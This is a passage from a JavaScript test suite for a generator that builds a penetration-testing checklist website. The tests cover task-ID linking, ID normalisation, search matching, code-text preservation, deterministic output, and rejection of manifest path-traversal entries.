  assert.equal(markdown, "Run <code v-pre>echo {{ x }} &lt;y&gt;</code> now.");
  const html = await renderMarkdown(markdown);
  assert.match(html, /<code v-pre>echo \{\{ x \}\} &lt;y&gt;<\/code>/);
});

test("links single, compound, abbreviated, and range task references", () => {
  assert.equal(link("| ok | **NET-02**. Next |"), "| ok | **[NET-02](./net-02)**. Next |");
  assert.equal(
    link("Verify through **SHELL-01/EXP-03**."),
    "Verify through **[SHELL-01](./shell-01)/[EXP-03](./exp-03)**.",
  );
  assert.equal(
    link("Use **WEB-06/08** for one input."),
    'Use **[WEB-06](./web-06)/[08](./web-08 "WEB-08")** for one input.',
  );
  assert.equal(
    link("Open only **LPRIV-01 through LPRIV-15**."),
    "Open only **[LPRIV-01](./lpriv-01) through [LPRIV-15](./lpriv-15)**.",
  );
  assert.equal(
    link("Next: NET-02/NET-05."),
    "Next: [NET-02](./net-02)/[NET-05](./net-05).",
  );
});

test("links both ends of an arrow-joined task sequence", () => {
  assert.equal(
    link("**NET-02 → NET-05**: verify, then continue."),
    "**[NET-02](./net-02) → [NET-05](./net-05)**: verify, then continue.",
  );
  assert.equal(link("**one matching → branch**"), "**one matching → branch**");
});

test("links task parts of a compound but leaves terminal states unlinked", () => {
  assert.equal(
    link("**NET-05/PAUSE-COVERAGE**; **PAUSE-COVERAGE**. Next: GAP-SERVICE."),
    "**[NET-05](./net-05)/PAUSE-COVERAGE**; **PAUSE-COVERAGE**. Next: GAP-SERVICE.",
  );
  assert.equal(
    link("**GAP-SERVICE/PAUSE-COVERAGE**"),
    "**GAP-SERVICE/PAUSE-COVERAGE**",
  );
});

test("leaves fenced commands, inline code, prose, and ordinary bold untouched", () => {
  const markdown = [
    "NET-02 already checked services; follow WEB-06/08 later.",
    "Run in **Kali Bash** with **AS-REP** context and `**NET-02**`.",
    "",
    "```text",
    "Next: NET-02. **WEB-99** **NET-05**",
    "```",
  ].join("\n");

  assert.equal(link(markdown), markdown);
});

test("rejects unknown task-like and terminal-like references", () => {
  assert.throws(() => link("**WEB-99**"), /Unknown route destination WEB-99/);
  assert.throws(() => link("**WEB-06/99**"), /Unknown route destination WEB-99/);
  assert.throws(() => link("**NET-02/PAUSE-NOWHERE**"), /Unknown route destination PAUSE-NOWHERE/);
  assert.throws(() => link("Return to AD-99 first."), /Unknown route destination AD-99/);
});

test("rejects manifest reference reads and writes outside owned paths", async () => {
  const manifest = JSON.parse(await readFile(manifestPath, "utf8"));
  const temporaryRoot = await mkdtemp(path.join(tmpdir(), "checklist-manifest-"));
  const temporaryContent = path.join(temporaryRoot, "content");
  const maliciousManifest = path.join(temporaryContent, "source.json");
  await mkdir(temporaryContent, { recursive: true });
  await writeFile(
    maliciousManifest,
    JSON.stringify({
      ...manifest,
      references: [
        { ...manifest.references[0], snapshotPath: "../outside.md" },
      ],
    }),
    { encoding: "utf8", flush: true },
  );

  try {
    await assert.rejects(
      generateSite({
        sourcePath,
        manifestPath: maliciousManifest,
        outputRoot: temporaryRoot,
      }),
      /Reference path outside content\/references/,
    );

    await writeFile(
      maliciousManifest,
      JSON.stringify({
        ...manifest,
        references: [
          { ...manifest.references[0], output: "../../index.md" },
        ],
      }),
      { encoding: "utf8", flush: true },
    );
    await assert.rejects(
      generateSite({
        sourcePath,
        manifestPath: maliciousManifest,
        outputRoot: temporaryRoot,
      }),
      /Invalid reference output/,
    );
  } finally {
    await rm(temporaryRoot, { recursive: true, force: true });
  }
});

test("generation is deterministic for identical input", async () => {
  const outputRoot = await mkdtemp(path.join(tmpdir(), "checklist-site-"));
  try {
    const first = await generateSite({ sourcePath, manifestPath, outputRoot });
    const firstDigest = await digestTree(outputRoot);
    const second = await generateSite({ sourcePath, manifestPath, outputRoot });
    const secondDigest = await digestTree(outputRoot);

    assert.equal(first.taskCount, 240);
    assert.equal(first.moduleCount, 48);
    assert.equal(first.sourceTaskCount, 245);
    assert.equal(first.sourceModuleCount, 49);
    assert.deepEqual(second, first);
    assert.equal(secondDigest, firstDigest);
  } finally {
    await rm(outputRoot, { recursive: true, force: true });
  }
});

// Ported from design/gemini (Slate & Signal): unit-level regression checks.

test("links arrow-joined task sequences in both directions", () => {
  const ids = new Set(["SSH-01", "SSH-02", "LNX-01", "LNX-03"]);
  assert.equal(
    linkTaskRoutes("Run **SSH-01 → SSH-02** then **LNX-01 → LNX-03**.", ids, new Set()),
    "Run **[SSH-01](./ssh-01) → [SSH-02](./ssh-02)** then **[LNX-01](./lnx-01) → [LNX-03](./lnx-03)**.",
  );
});

test("normalizes loose task IDs and matches by ID or keyword", () => {
  assert.equal(normalizeTaskId("net1"), "NET-01");
  assert.equal(normalizeTaskId("web 9"), "WEB-09");
  assert.equal(normalizeTaskId("lpriv-2"), "LPRIV-02");
  assert.equal(normalizeTaskId("AD37"), "AD-37");
  assert.equal(normalizeTaskId("kerberoast"), null);

  const tasks = [
    { id: "NET-01", title: "Check connectivity", module: "Network" },
    { id: "WEB-09", title: "Inspect source and cookies", module: "HTTP" },
    { id: "AD-14", title: "Kerberoast service accounts", module: "AD" },
  ];
  assert.deepEqual(matchTasks(tasks, "web9").map((task) => task.id), ["WEB-09"]);
  assert.deepEqual(matchTasks(tasks, "kerberoast").map((task) => task.id), ["AD-14"]);
  assert.deepEqual(matchTasks(tasks, "http").map((task) => task.id), ["WEB-09"]);
});

test("codeText preserves exact source text without trimming or stripping shell prompts", () => {
  const fakeCode = (lines) => ({
    children: lines.map((textContent) => ({
      classList: { contains: (name) => name === "line" },
      textContent,
    })),
  });
  assert.equal(
    codeText(fakeCode(["$ ping -c 2 <IP_ADDRESS>", "> SELECT @@version;", "  indented", ""])),
    "$ ping -c 2 <IP_ADDRESS>\n> SELECT @@version;\n  indented\n",
  );
  assert.equal(
    codeText({ children: [], textContent: "  $ keep leading space and prompt  \n" }),
    "  $ keep leading space and prompt  \n",
  );
});
